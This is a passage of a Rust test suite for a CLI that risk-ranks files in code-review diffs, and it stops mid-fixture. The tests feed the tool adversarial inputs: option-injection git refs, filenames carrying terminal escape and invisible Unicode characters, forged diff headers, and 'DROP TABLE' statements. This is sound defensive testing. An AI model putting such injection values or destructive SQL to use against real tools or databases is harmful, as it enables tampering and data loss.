//! End-to-end CLI tests for `coco-skill-tools review-triage`.
#![forbid(unsafe_code)]

use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::sync::atomic::{AtomicU64, Ordering};

use coco_core::json::{parse_json, JsonValue, MAX_CLI_JSON_BYTES};

const BIN_PATH: &str = env!("CARGO_BIN_EXE_coco-skill-tools");
const FORBIDDEN_PHRASES: &[&str] = &["approve", "approved", "lgtm", "safe to merge"];

const SIX_FILE_FIXTURE: &str = "\
diff --git a/README.md b/README.md
index 1111111..2222222 100644
--- a/README.md
+++ b/README.md
@@ -1,2 +1,3 @@
 # Demo Project
 
+Added a short usage note.
diff --git a/tests/new.test.js b/tests/new.test.js
new file mode 100644
index 0000000..3333333
--- /dev/null
+++ b/tests/new.test.js
@@ -0,0 +1,3 @@
+test('adds numbers', () => {
+  expect(1 + 1).toBe(2);
+});
diff --git a/src/util.js b/src/util.js
index 4444444..5555555 100644
--- a/src/util.js
+++ b/src/util.js
@@ -1,3 +1,3 @@
 function add(a, b) {
-  return a + b;   
+  return a + b;
 }
diff --git a/package-lock.json b/package-lock.json
index 6666666..7777777 100644
--- a/package-lock.json
+++ b/package-lock.json
@@ -1,3 +1,3 @@
 {
-  \"lockfileVersion\": 2
+  \"lockfileVersion\": 3
 }
diff --git a/src/auth/middleware.js b/src/auth/middleware.js
index 8888888..9999999 100644
--- a/src/auth/middleware.js
+++ b/src/auth/middleware.js
@@ -1,2 +1,3 @@
 export function requireSession(req) {
+  if (!req.header('authorization')) return false;
   return true;
 }
diff --git a/db/migrations/002_add_col.sql b/db/migrations/002_add_col.sql
new file mode 100644
index 0000000..aaaaaaa
--- /dev/null
+++ b/db/migrations/002_add_col.sql
@@ -0,0 +1 @@
+ALTER TABLE accounts ADD COLUMN display_name TEXT;
";

static TEMP_DIR_COUNTER: AtomicU64 = AtomicU64::new(0);

struct TempDirGuard {
    path: PathBuf,
}

impl TempDirGuard {
    fn new(label: &str) -> Self {
        let sequence = TEMP_DIR_COUNTER.fetch_add(1, Ordering::Relaxed);
        let path = std::env::temp_dir().join(format!(
            "coco-review-triage-test-{label}-{}-{sequence}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&path);
        fs::create_dir_all(&path).expect("failed to create temporary test directory");
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }

    fn write_file(&self, relative_path: &str, contents: &str) -> PathBuf {
        self.write_bytes(relative_path, contents.as_bytes())
    }

    fn write_bytes(&self, relative_path: &str, contents: &[u8]) -> PathBuf {
        let file_path = self.path.join(relative_path);
        if let Some(parent) = file_path.parent() {
            fs::create_dir_all(parent).expect("failed to create parent directory");
        }
        fs::write(&file_path, contents).expect("failed to write test file");
        file_path
    }
}

impl Drop for TempDirGuard {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.path);
    }
}

fn run_cli(args: &[&str]) -> Output {
    Command::new(BIN_PATH)
        .args(args)
        .stdin(Stdio::null())
        .output()
        .expect("failed to spawn coco-skill-tools")
}

fn exit_code(output: &Output) -> i32 {
    output.status.code().expect("process exited via signal")
}

fn stdout_text(output: &Output) -> String {
    String::from_utf8_lossy(&output.stdout).into_owned()
}

fn stderr_text(output: &Output) -> String {
    String::from_utf8_lossy(&output.stderr).into_owned()
}

fn assert_no_forbidden_phrases(label: &str, text: &str) {
    let lower = text.to_ascii_lowercase();
    for phrase in FORBIDDEN_PHRASES {
        assert!(
            !lower.contains(phrase),
            "{label} must not contain forbidden phrase {phrase:?}, got:\n{text}"
        );
    }
}

fn run_git(repo: &Path, args: &[&str]) -> String {
    let output = Command::new("git")
        .arg("-c")
        .arg("core.hooksPath=/dev/null")
        .arg("-c")
        .arg("user.name=Test User")
        .arg("-c")
        .arg("user.email=test@example.com")
        .arg("-C")
        .arg(repo)
        .args(args)
        .env("GIT_TERMINAL_PROMPT", "0")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .output()
        .expect("failed to execute git");
    assert!(
        output.status.success(),
        "git {args:?} failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    String::from_utf8_lossy(&output.stdout).trim().to_owned()
}

fn file_entry<'a>(files: &'a [JsonValue], target_path: &str) -> &'a JsonValue {
    files
        .iter()
        .find(|entry| {
            entry
                .as_object()
                .and_then(|obj| obj.get("path"))
                .and_then(JsonValue::as_str)
                == Some(target_path)
        })
        .unwrap_or_else(|| panic!("missing file entry for {target_path} in {files:?}"))
}

#[test]
fn six_file_fixture_matches_tiers_ordering_and_safety_rules() {
    let temp = TempDirGuard::new("six-file");
    let diff_path = temp.write_file("change.diff", SIX_FILE_FIXTURE);
    let out_path = temp.path().join("review-triage.md");
    let diff_arg = diff_path.to_str().expect("utf8 path");
    let out_arg = out_path.to_str().expect("utf8 path");

    let md_output = run_cli(&["review-triage", "--diff-file", diff_arg, "--out", out_arg]);
    assert_eq!(
        exit_code(&md_output),
        0,
        "stderr: {}",
        stderr_text(&md_output)
    );

    let markdown = fs::read_to_string(&out_path).expect("review-triage.md should be written");
    assert_eq!(markdown.trim_end(), stdout_text(&md_output).trim_end());
    assert!(markdown.contains("# Review Triage"));
    assert!(markdown.contains("## High-Risk Read-First"));
    assert!(markdown.contains("## File Classifications"));
    assert!(markdown.contains("## Review Checklist"));
    assert!(markdown.contains("## Not Assessed"));
    assert!(markdown.to_ascii_lowercase().contains("not assessed"));
    assert_no_forbidden_phrases("markdown", &markdown);

    let json_output = run_cli(&["review-triage", "--diff-file", diff_arg, "--json"]);
    assert_eq!(
        exit_code(&json_output),
        0,
        "stderr: {}",
        stderr_text(&json_output)
    );
    let json_stdout = stdout_text(&json_output);
    assert!(
        json_stdout.len() <= MAX_CLI_JSON_BYTES,
        "JSON stdout exceeded MAX_CLI_JSON_BYTES"
    );
    assert_no_forbidden_phrases("json", &json_stdout);

    let parsed = parse_json(json_stdout.trim_end().as_bytes(), MAX_CLI_JSON_BYTES)
        .expect("JSON output must be valid RFC 8259 JSON");
    let root = parsed.as_object().expect("root must be object");
    assert_eq!(root["truncated"].as_bool(), Some(false));
    assert!(json_stdout.to_ascii_lowercase().contains("not assessed"));

    let summary = root["summary"].as_object().expect("summary must be object");
    assert_eq!(summary["total_files"].as_u64(), Some(6));
    assert_eq!(summary["high"].as_u64(), Some(3));
    assert_eq!(summary["medium"].as_u64(), Some(0));
    assert_eq!(summary["low"].as_u64(), Some(3));

    let files = root["files"].as_array().expect("files must be array");
    assert_eq!(files.len(), 6);

    let expected = [
        (
            "db/migrations/002_add_col.sql",
            "HIGH",
            "database_migration",
        ),
        (
            "package-lock.json",
            "HIGH",
            "dependency_lockfile_or_manifest",
        ),
        ("src/auth/middleware.js", "HIGH", "auth_or_security_path"),
        ("README.md", "LOW", "documentation_only"),
        ("src/util.js", "LOW", "whitespace_only_change"),
        ("tests/new.test.js", "LOW", "test_only_change"),
    ];

    for (index, (path, risk, rule)) in expected.iter().enumerate() {
        let row = files[index].as_object().expect("file row must be object");
        assert_eq!(
            row["path"].as_str(),
            Some(*path),
            "order mismatch at {index}"
        );
        assert_eq!(
            row["risk"].as_str(),
            Some(*risk),
            "risk mismatch for {path}"
        );
        assert_eq!(
            row["rule"].as_str(),
            Some(*rule),
            "rule mismatch for {path}"
        );
        assert!(
            row["evidence"]
                .as_str()
                .is_some_and(|text| !text.is_empty()),
            "evidence must be non-empty for {path}"
        );
    }

    let table_section = markdown
        .split("## File Classifications")
        .nth(1)
        .expect("missing classification section");
    let high_positions = [
        "db/migrations/002_add_col.sql",
        "package-lock.json",
        "src/auth/middleware.js",
    ]
    .map(|name| {
        table_section
            .find(name)
            .expect("high file missing in markdown table")
    });
    let low_positions = ["README.md", "src/util.js", "tests/new.test.js"].map(|name| {
        table_section
            .find(name)
            .expect("low file missing in markdown table")
    });
    for high_pos in high_positions {
        for low_pos in low_positions {
            assert!(
                high_pos < low_pos,
                "all HIGH files must appear before all LOW files in markdown"
            );
        }
    }

    for (path, risk, rule) in expected {
        let line = table_section
            .lines()
            .find(|line| line.contains(path))
            .unwrap_or_else(|| panic!("missing table row for {path}"));
        assert!(line.contains(risk), "row missing tier {risk}: {line}");
        assert!(line.contains(rule), "row missing rule {rule}: {line}");
    }

    let combined_out = temp.path().join("combined.md");
    let combined_output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_arg,
        "--out",
        combined_out.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(
        exit_code(&combined_output),
        0,
        "stderr: {}",
        stderr_text(&combined_output)
    );
    let combined_json = stdout_text(&combined_output);
    let _ = parse_json(combined_json.trim_end().as_bytes(), MAX_CLI_JSON_BYTES)
        .expect("stdout must remain valid JSON when --out and --json are combined");
    let combined_md = fs::read_to_string(&combined_out).expect("combined.md should exist");
    assert!(combined_md.contains("# Review Triage"));
    assert_no_forbidden_phrases("combined markdown", &combined_md);
    assert_no_forbidden_phrases("combined json", &combined_json);
}

#[test]
fn hunk_counter_prevents_fake_headers_inside_hunks_from_splitting_files() {
    let adversarial_diff = "\
diff --git a/src/parser.js b/src/parser.js
index 1111111..2222222 100644
--- a/src/parser.js
+++ b/src/parser.js
@@ -1,2 +1,7 @@
 export function exampleDiff() {
+  return [
+    'diff --git a/README.md b/README.md',
+    '--- a/README.md',
+    '+++ b/README.md',
+    '@@ -1,1 +1,1 @@',
+  ].join('\\n');
 }
diff --git a/docs/guide.md b/docs/guide.md
index 3333333..4444444 100644
--- a/docs/guide.md
+++ b/docs/guide.md
@@ -1,1 +1,2 @@
 # Guide
+Extra paragraph.
";
    let temp = TempDirGuard::new("adversarial-hunk");
    let diff_path = temp.write_file("adversarial.diff", adversarial_diff);

    let output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));

    let parsed = parse_json(
        stdout_text(&output).trim_end().as_bytes(),
        MAX_CLI_JSON_BYTES,
    )
    .expect("valid JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();
    assert_eq!(
        files.len(),
        2,
        "fake headers inside hunk must not create extra file entries: {files:?}"
    );

    let parser_entry = file_entry(files, "src/parser.js").as_object().unwrap();
    assert_eq!(parser_entry["risk"].as_str(), Some("MEDIUM"));
    assert_eq!(parser_entry["rule"].as_str(), Some("standard_code_change"));
    assert_eq!(parser_entry["added_lines"].as_u64(), Some(6));
    assert_eq!(parser_entry["removed_lines"].as_u64(), Some(0));

    let guide_entry = file_entry(files, "docs/guide.md").as_object().unwrap();
    assert_eq!(guide_entry["risk"].as_str(), Some("LOW"));
    assert_eq!(guide_entry["rule"].as_str(), Some("documentation_only"));
}

#[test]
fn base_ref_mode_is_read_only_and_rejects_option_injection() {
    let temp = TempDirGuard::new("git-base");
    let repo = temp.path();

    run_git(repo, &["init", "-b", "main"]);
    temp.write_file("README.md", "# Demo\n");
    temp.write_file(
        "src/util.js",
        "function add(a, b) {\n  return a + b;   \n}\n",
    );
    run_git(repo, &["add", "."]);
    run_git(repo, &["commit", "-m", "initial commit"]);

    run_git(repo, &["checkout", "-b", "feature"]);
    temp.write_file("README.md", "# Demo\n\nUpdated.\n");
    temp.write_file("src/util.js", "function add(a, b) {\n  return a + b;\n}\n");
    temp.write_file(
        "src/auth/middleware.js",
        "export function guard() { return true; }\n",
    );
    temp.write_file(
        "db/migrations/001_init.sql",
        "CREATE TABLE items (id INT);\n",
    );
    temp.write_file("tests/util.test.js", "test('ok', () => {});\n");
    run_git(repo, &["add", "."]);
    run_git(repo, &["commit", "-m", "feature changes"]);

    let head_before = run_git(repo, &["rev-parse", "HEAD"]);
    let status_before = run_git(repo, &["status", "--short"]);
    assert!(status_before.is_empty());

    let output = run_cli(&[
        "review-triage",
        "--repo",
        repo.to_str().expect("utf8 path"),
        "--base",
        "main",
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));

    let head_after = run_git(repo, &["rev-parse", "HEAD"]);
    let status_after = run_git(repo, &["status", "--short"]);
    assert_eq!(head_before, head_after, "HEAD must not change");
    assert!(status_after.is_empty(), "repo must remain clean");

    let parsed = parse_json(
        stdout_text(&output).trim_end().as_bytes(),
        MAX_CLI_JSON_BYTES,
    )
    .expect("valid JSON");
    let root = parsed.as_object().unwrap();
    let files = root["files"].as_array().unwrap();
    assert_eq!(files.len(), 5);
    assert_eq!(
        file_entry(files, "db/migrations/001_init.sql")
            .as_object()
            .unwrap()["risk"]
            .as_str(),
        Some("HIGH")
    );
    assert_eq!(
        file_entry(files, "src/auth/middleware.js")
            .as_object()
            .unwrap()["risk"]
            .as_str(),
        Some("HIGH")
    );
    assert_eq!(
        file_entry(files, "README.md").as_object().unwrap()["risk"].as_str(),
        Some("LOW")
    );
    assert_eq!(
        file_entry(files, "src/util.js").as_object().unwrap()["rule"].as_str(),
        Some("whitespace_only_change")
    );
    assert_eq!(
        file_entry(files, "tests/util.test.js").as_object().unwrap()["rule"].as_str(),
        Some("test_only_change")
    );

    for bad_ref in ["--evil-flag", "-n", "", "   "] {
        let bad = run_cli(&[
            "review-triage",
            "--repo",
            repo.to_str().expect("utf8 path"),
            "--base",
            bad_ref,
        ]);
        assert_eq!(
            exit_code(&bad),
            2,
            "expected exit 2 for bad ref {bad_ref:?}, got stderr: {}",
            stderr_text(&bad)
        );
    }
}

#[test]
fn empty_diff_help_and_invalid_cli_flags_behave_fail_closed() {
    let help = run_cli(&["review-triage", "--help"]);
    assert_eq!(exit_code(&help), 0);
    assert!(stdout_text(&help).contains("review-triage"));

    for bad_args in [
        &["review-triage"][..],
        &["review-triage", "--diff-file"][..],
        &["review-triage", "--base"][..],
        &["review-triage", "--repo"][..],
        &["review-triage", "--out"][..],
        &["review-triage", "--unknown"][..],
        &["review-triage", "--diff-file", "a.diff", "--base", "main"][..],
    ] {
        let output = run_cli(bad_args);
        assert_eq!(
            exit_code(&output),
            2,
            "expected exit 2 for {bad_args:?}, stderr: {}",
            stderr_text(&output)
        );
        assert!(!stderr_text(&output).is_empty());
    }

    let temp = TempDirGuard::new("empty-diff");
    let empty_diff = temp.write_file("empty.diff", "");
    let empty_out = run_cli(&[
        "review-triage",
        "--diff-file",
        empty_diff.to_str().expect("utf8 path"),
    ]);
    assert_eq!(
        exit_code(&empty_out),
        0,
        "stderr: {}",
        stderr_text(&empty_out)
    );
    let markdown = stdout_text(&empty_out);
    assert!(markdown.contains("Total files: 0"));
    assert!(markdown.contains("None."));
    assert!(markdown.to_ascii_lowercase().contains("not assessed"));
    assert_no_forbidden_phrases("empty markdown", &markdown);

    let empty_json = run_cli(&[
        "review-triage",
        "--diff-file",
        empty_diff.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&empty_json), 0);
    let parsed = parse_json(
        stdout_text(&empty_json).trim_end().as_bytes(),
        MAX_CLI_JSON_BYTES,
    )
    .expect("valid JSON");
    assert_eq!(
        parsed.as_object().unwrap()["summary"].as_object().unwrap()["total_files"].as_u64(),
        Some(0)
    );
    assert_no_forbidden_phrases("empty json", &stdout_text(&empty_json));

    let dir_input = run_cli(&[
        "review-triage",
        "--diff-file",
        temp.path().to_str().unwrap(),
    ]);
    assert_eq!(exit_code(&dir_input), 2);
}

#[cfg(unix)]
#[test]
fn symlink_diff_file_and_symlink_out_fail_closed() {
    use std::os::unix::fs::symlink;

    let temp = TempDirGuard::new("symlinks");
    let real_diff = temp.write_file("real.diff", SIX_FILE_FIXTURE);
    let link_diff = temp.path().join("link.diff");
    symlink(&real_diff, &link_diff).expect("failed to create diff symlink");

    let diff_out = run_cli(&[
        "review-triage",
        "--diff-file",
        link_diff.to_str().expect("utf8 path"),
    ]);
    assert_eq!(exit_code(&diff_out), 2);
    assert!(stderr_text(&diff_out)
        .to_ascii_lowercase()
        .contains("symlink"));

    let sentinel = temp.write_file("sentinel.md", "KEEP ME");
    let link_out = temp.path().join("link.md");
    symlink(&sentinel, &link_out).expect("failed to create out symlink");

    let out_res = run_cli(&[
        "review-triage",
        "--diff-file",
        real_diff.to_str().expect("utf8 path"),
        "--out",
        link_out.to_str().expect("utf8 path"),
    ]);
    assert_eq!(exit_code(&out_res), 2);
    assert!(stderr_text(&out_res)
        .to_ascii_lowercase()
        .contains("symlink"));
    assert_eq!(fs::read_to_string(&sentinel).unwrap(), "KEEP ME");
}

fn is_forbidden_rendered_char(ch: char) -> bool {
    let code = ch as u32;
    matches!(
        code,
        0x00..=0x1F
            | 0x7F..=0x9F
            | 0x00AD
            | 0x061C
            | 0x180E
            | 0x200B..=0x200F
            | 0x202A..=0x202E
            | 0x2060..=0x2069
            | 0x3164
            | 0xFEFF
            | 0xE0000..=0xE007F
            | 0xE0100..=0xE01EF
    )
}

fn count_unescaped_pipes(line: &str) -> usize {
    let bytes = line.as_bytes();
    let mut count = 0usize;
    let mut index = 0usize;
    while index < bytes.len() {
        if bytes[index] == b'|' && (index == 0 || bytes[index - 1] != b'\\') {
            count += 1;
        }
        index += 1;
    }
    count
}

#[test]
fn hostile_control_and_invisible_unicode_paths_are_escaped_in_markdown_and_json() {
    let invisible_samples = [
        '\u{0007}',
        '\u{001B}',
        '\u{007F}',
        '\u{0085}',
        '\u{009B}',
        '\u{00AD}',
        '\u{061C}',
        '\u{180E}',
        '\u{200B}',
        '\u{200F}',
        '\u{202A}',
        '\u{202E}',
        '\u{2060}',
        '\u{2069}',
        '\u{3164}',
        '\u{FEFF}',
        '\u{E0000}',
        '\u{E007F}',
        '\u{E0100}',
        '\u{E01EF}',
    ];
    let mut invisible_name = String::from("src/inv_");
    for ch in invisible_samples {
        invisible_name.push(ch);
    }
    invisible_name.push_str(".js");

    let diff = format!(
        "\
diff --git a/src/\x1b[31mred.js b/src/\x1b[31mred.js
index 1111111..2222222 100644
--- a/src/\x1b[31mred.js
+++ b/src/\x1b[31mred.js
@@ -1,1 +1,2 @@
 const a = 1;
+const b = 2;
diff --git a/hooks/\x1b[31mpre.sh b/hooks/\x1b[31mpre.sh
index 1111111..2222222 100644
--- a/hooks/\x1b[31mpre.sh
+++ b/hooks/\x1b[31mpre.sh
@@ -1,1 +1,2 @@
 #!/bin/sh
+echo ok
diff --git \"a/src/line1\\nline2\\r.js\" \"b/src/line1\\nline2\\r.js\"
index 1111111..2222222 100644
--- \"a/src/line1\\nline2\\r.js\"
+++ \"b/src/line1\\nline2\\r.js\"
@@ -1,1 +1,2 @@
 const x = 1;
+const y = 2;
diff --git a/{invisible_name} b/{invisible_name}
index 1111111..2222222 100644
--- a/{invisible_name}
+++ b/{invisible_name}
@@ -1,1 +1,2 @@
 const m = 1;
+const n = 2;
diff --git a/src/col|break`tick.js b/src/col|break`tick.js
index 1111111..2222222 100644
--- a/src/col|break`tick.js
+++ b/src/col|break`tick.js
@@ -1,1 +1,2 @@
 const p = 1;
+const q = 2;
"
    );

    let temp = TempDirGuard::new("control-escape");
    let diff_path = temp.write_file("hostile.diff", &diff);
    let out_path = temp.path().join("review-triage.md");
    let diff_arg = diff_path.to_str().expect("utf8 path");
    let out_arg = out_path.to_str().expect("utf8 path");

    let md_output = run_cli(&["review-triage", "--diff-file", diff_arg, "--out", out_arg]);
    assert_eq!(
        exit_code(&md_output),
        0,
        "stderr: {}",
        stderr_text(&md_output)
    );
    assert!(
        !md_output.stdout.contains(&0x1B),
        "raw ESC byte leaked into markdown stdout"
    );
    let markdown = fs::read_to_string(&out_path).expect("markdown file should exist");
    assert!(
        !markdown.as_bytes().contains(&0x1B),
        "raw ESC byte leaked into markdown file"
    );
    assert_no_forbidden_phrases("hostile markdown", &markdown);
    assert!(markdown.contains("src/<U+001B>[31mred.js"));
    assert!(markdown.contains("hooks/<U+001B>[31mpre.sh"));
    assert!(markdown.contains("src/line1<U+000A>line2<U+000D>.js"));

    for ch in invisible_samples {
        let marker = format!("<U+{:04X}>", ch as u32);
        assert!(
            markdown.contains(&marker),
            "markdown missing escape marker {marker}"
        );
        assert!(
            !markdown.contains(ch),
            "markdown leaked raw forbidden char {marker}"
        );
    }

    let table_section = markdown
        .split("## File Classifications")
        .nth(1)
        .expect("missing table section");
    let pipe_row = table_section
        .lines()
        .find(|line| line.contains("col\\|break'tick.js"))
        .expect("pipe and backtick filename must be safely escaped in table");
    assert_eq!(
        count_unescaped_pipes(pipe_row),
        7,
        "hostile filename must not break markdown table columns: {pipe_row}"
    );

    let json_output = run_cli(&["review-triage", "--diff-file", diff_arg, "--json"]);
    assert_eq!(
        exit_code(&json_output),
        0,
        "stderr: {}",
        stderr_text(&json_output)
    );
    assert!(
        !json_output.stdout.contains(&0x1B),
        "raw ESC byte leaked into JSON stdout"
    );
    let json_stdout = stdout_text(&json_output);
    assert_no_forbidden_phrases("hostile json", &json_stdout);

    let parsed = parse_json(json_stdout.trim_end().as_bytes(), MAX_CLI_JSON_BYTES)
        .expect("JSON output must be valid RFC 8259 JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();
    assert_eq!(files.len(), 5);

    for entry in files {
        let row = entry.as_object().unwrap();
        let path = row["path"].as_str().unwrap();
        let evidence = row["evidence"].as_str().unwrap();
        for (field, value) in [("path", path), ("evidence", evidence)] {
            if let Some(bad) = value.chars().find(|ch| is_forbidden_rendered_char(*ch)) {
                panic!(
                    "JSON {field} leaked forbidden char <U+{:04X}>: {value:?}",
                    bad as u32
                );
            }
        }
    }

    let ansi_entry = file_entry(files, "src/<U+001B>[31mred.js")
        .as_object()
        .unwrap();
    assert_eq!(ansi_entry["risk"].as_str(), Some("MEDIUM"));

    let hook_entry = file_entry(files, "hooks/<U+001B>[31mpre.sh")
        .as_object()
        .unwrap();
    assert_eq!(hook_entry["risk"].as_str(), Some("HIGH"));
    assert_eq!(
        hook_entry["rule"].as_str(),
        Some("agent_instruction_or_hook")
    );
    assert!(
        hook_entry["evidence"]
            .as_str()
            .unwrap()
            .contains("hooks/<U+001B>[31mpre.sh"),
        "evidence must escape path control bytes: {:?}",
        hook_entry["evidence"]
    );

    let newline_entry = file_entry(files, "src/line1<U+000A>line2<U+000D>.js")
        .as_object()
        .unwrap();
    assert_eq!(newline_entry["risk"].as_str(), Some("MEDIUM"));
}

#[test]
fn agent_instruction_and_hook_files_classify_as_high_while_docs_stay_low() {
    let diff = "\
diff --git a/AGENTS.md b/AGENTS.md
index 1111111..2222222 100644
--- a/AGENTS.md
+++ b/AGENTS.md
@@ -1,1 +1,2 @@
 # Rules
+New agent directive.
diff --git a/CLAUDE.md b/CLAUDE.md
index 1111111..2222222 100644
--- a/CLAUDE.md
+++ b/CLAUDE.md
@@ -1,1 +1,2 @@
 # Guide
+Follow new instruction.
diff --git a/skills/foo/SKILL.md b/skills/foo/SKILL.md
index 1111111..2222222 100644
--- a/skills/foo/SKILL.md
+++ b/skills/foo/SKILL.md
@@ -1,1 +1,2 @@
 # Skill
+Run helper command.
diff --git a/nested/agents.md b/nested/agents.md
index 1111111..2222222 100644
--- a/nested/agents.md
+++ b/nested/agents.md
@@ -1,1 +1,2 @@
 # Nested
+Lowercase agent file.
diff --git a/hooks/pre.sh b/hooks/pre.sh
index 1111111..2222222 100644
--- a/hooks/pre.sh
+++ b/hooks/pre.sh
@@ -1,1 +1,2 @@
 #!/bin/sh
+echo hook
diff --git a/.claude/settings.json b/.claude/settings.json
index 1111111..2222222 100644
--- a/.claude/settings.json
+++ b/.claude/settings.json
@@ -1,1 +1,2 @@
 {}
+// setting
diff --git a/README.md b/README.md
index 1111111..2222222 100644
--- a/README.md
+++ b/README.md
@@ -1,1 +1,2 @@
 # Demo
+Docs note.
diff --git a/docs/overview.md b/docs/overview.md
index 1111111..2222222 100644
--- a/docs/overview.md
+++ b/docs/overview.md
@@ -1,1 +1,2 @@
 # Overview
+More prose.
diff --git a/CHANGELOG.md b/CHANGELOG.md
index 1111111..2222222 100644
--- a/CHANGELOG.md
+++ b/CHANGELOG.md
@@ -1,1 +1,2 @@
 # Changelog
+- Note.
diff --git a/LICENSE.md b/LICENSE.md
index 1111111..2222222 100644
--- a/LICENSE.md
+++ b/LICENSE.md
@@ -1,1 +1,2 @@
 MIT
+Copyright line.
";
    let temp = TempDirGuard::new("agent-files");
    let diff_path = temp.write_file("agent.diff", diff);

    let output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));
    let json_stdout = stdout_text(&output);
    assert_no_forbidden_phrases("agent files json", &json_stdout);

    let parsed =
        parse_json(json_stdout.trim_end().as_bytes(), MAX_CLI_JSON_BYTES).expect("valid JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();
    assert_eq!(files.len(), 10);

    for high_path in [
        "AGENTS.md",
        "CLAUDE.md",
        "skills/foo/SKILL.md",
        "nested/agents.md",
        "hooks/pre.sh",
        ".claude/settings.json",
    ] {
        let entry = file_entry(files, high_path).as_object().unwrap();
        assert_eq!(
            entry["risk"].as_str(),
            Some("HIGH"),
            "expected HIGH for {high_path}: {entry:?}"
        );
        assert_eq!(
            entry["rule"].as_str(),
            Some("agent_instruction_or_hook"),
            "expected agent_instruction_or_hook for {high_path}: {entry:?}"
        );
    }

    for low_path in [
        "README.md",
        "docs/overview.md",
        "CHANGELOG.md",
        "LICENSE.md",
    ] {
        let entry = file_entry(files, low_path).as_object().unwrap();
        assert_eq!(
            entry["risk"].as_str(),
            Some("LOW"),
            "expected LOW for {low_path}: {entry:?}"
        );
        assert_eq!(
            entry["rule"].as_str(),
            Some("documentation_only"),
            "expected documentation_only for {low_path}: {entry:?}"
        );
    }
}

#[test]
fn diff_headers_with_timestamps_and_invalid_utf8_with_drop_table_classify_high() {
    let mut raw_diff = Vec::new();
    raw_diff.extend_from_slice(
        concat!(
            "--- a/db/migrations/001.sql\t2027-01-01\n",
            "+++ b/db/migrations/001.sql\t2027-01-01\n",
            "@@ -0,0 +1 @@\n",
            "+CREATE TABLE items (id INT);\n",
            "diff --git a/src/raw_query.js b/src/raw_query.js\n",
            "index 1111111..2222222 100644\n",
            "--- a/src/raw_query.js\n",
            "+++ b/src/raw_query.js\n",
            "@@ -1,1 +1,2 @@\n",
            " const ok = 1;\n",
            "+",
        )
        .as_bytes(),
    );
    raw_diff.push(0xFF);
    raw_diff.extend_from_slice(b"DROP TABLE users;\n");
    raw_diff.extend_from_slice(
        concat!(
            "diff --git a/src/split_query.js b/src/split_query.js\n",
            "index 1111111..2222222 100644\n",
            "--- a/src/split_query.js\n",
            "+++ b/src/split_query.js\n",
            "@@ -1,1 +1,3 @@\n",
            " const ok = 1;\n",
            "+DROP \\\n",
            "+  TABLE sessions;\n",
            "diff --git a/docs/after.md b/docs/after.md\n",
            "index 1111111..2222222 100644\n",
            "--- a/docs/after.md\n",
            "+++ b/docs/after.md\n",
            "@@ -1,1 +1,2 @@\n",
            " # After\n",
            "+Clean trailing file.\n",
        )
        .as_bytes(),
    );

    let temp = TempDirGuard::new("timestamp-utf8");
    let diff_path = temp.write_bytes("raw.diff", &raw_diff);

    let output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));
    let json_stdout = stdout_text(&output);
    assert_no_forbidden_phrases("timestamp utf8 json", &json_stdout);

    let parsed =
        parse_json(json_stdout.trim_end().as_bytes(), MAX_CLI_JSON_BYTES).expect("valid JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();
    assert_eq!(files.len(), 4);

    let migration = file_entry(files, "db/migrations/001.sql")
        .as_object()
        .unwrap();
    assert_eq!(migration["risk"].as_str(), Some("HIGH"));
    assert_eq!(migration["rule"].as_str(), Some("database_migration"));

    let raw_query = file_entry(files, "src/raw_query.js").as_object().unwrap();
    assert_eq!(raw_query["risk"].as_str(), Some("HIGH"));
    assert_eq!(raw_query["rule"].as_str(), Some("high_risk_diff_content"));

    let split_query = file_entry(files, "src/split_query.js").as_object().unwrap();
    assert_eq!(split_query["risk"].as_str(), Some("HIGH"));
    assert_eq!(split_query["rule"].as_str(), Some("high_risk_diff_content"));

    let after = file_entry(files, "docs/after.md").as_object().unwrap();
    assert_eq!(after["risk"].as_str(), Some("LOW"));
    assert_eq!(after["rule"].as_str(), Some("documentation_only"));
}

#[test]
fn documentation_classification_uses_file_ending_only() {
    let diff = "\
diff --git a/docs/server.js b/docs/server.js
index 1111111..2222222 100644
--- a/docs/server.js
+++ b/docs/server.js
@@ -1,1 +1,2 @@
 const port = 8080;
+module.exports = port;
diff --git a/src/license_check.rs b/src/license_check.rs
index 1111111..2222222 100644
--- a/src/license_check.rs
+++ b/src/license_check.rs
@@ -1,1 +1,2 @@
 fn valid() -> bool {
+    true
diff --git a/tools/readme_render.py b/tools/readme_render.py
index 1111111..2222222 100644
--- a/tools/readme_render.py
+++ b/tools/readme_render.py
@@ -1,1 +1,2 @@
 def render():
+    return ''
diff --git a/LICENSE b/LICENSE
index 1111111..2222222 100644
--- a/LICENSE
+++ b/LICENSE
@@ -1,1 +1,2 @@
 MIT
+All rights reserved.
diff --git a/requirements-dev.txt b/requirements-dev.txt
index 1111111..2222222 100644
--- a/requirements-dev.txt
+++ b/requirements-dev.txt
@@ -1,1 +1,2 @@
 pytest==8.0.0
+ruff==0.5.0
diff --git a/constraints-prod.txt b/constraints-prod.txt
index 1111111..2222222 100644
--- a/constraints-prod.txt
+++ b/constraints-prod.txt
@@ -1,1 +1,2 @@
 requests==2.32.0
+urllib3==2.2.2
diff --git a/CMakeLists.txt b/CMakeLists.txt
index 1111111..2222222 100644
--- a/CMakeLists.txt
+++ b/CMakeLists.txt
@@ -1,1 +1,2 @@
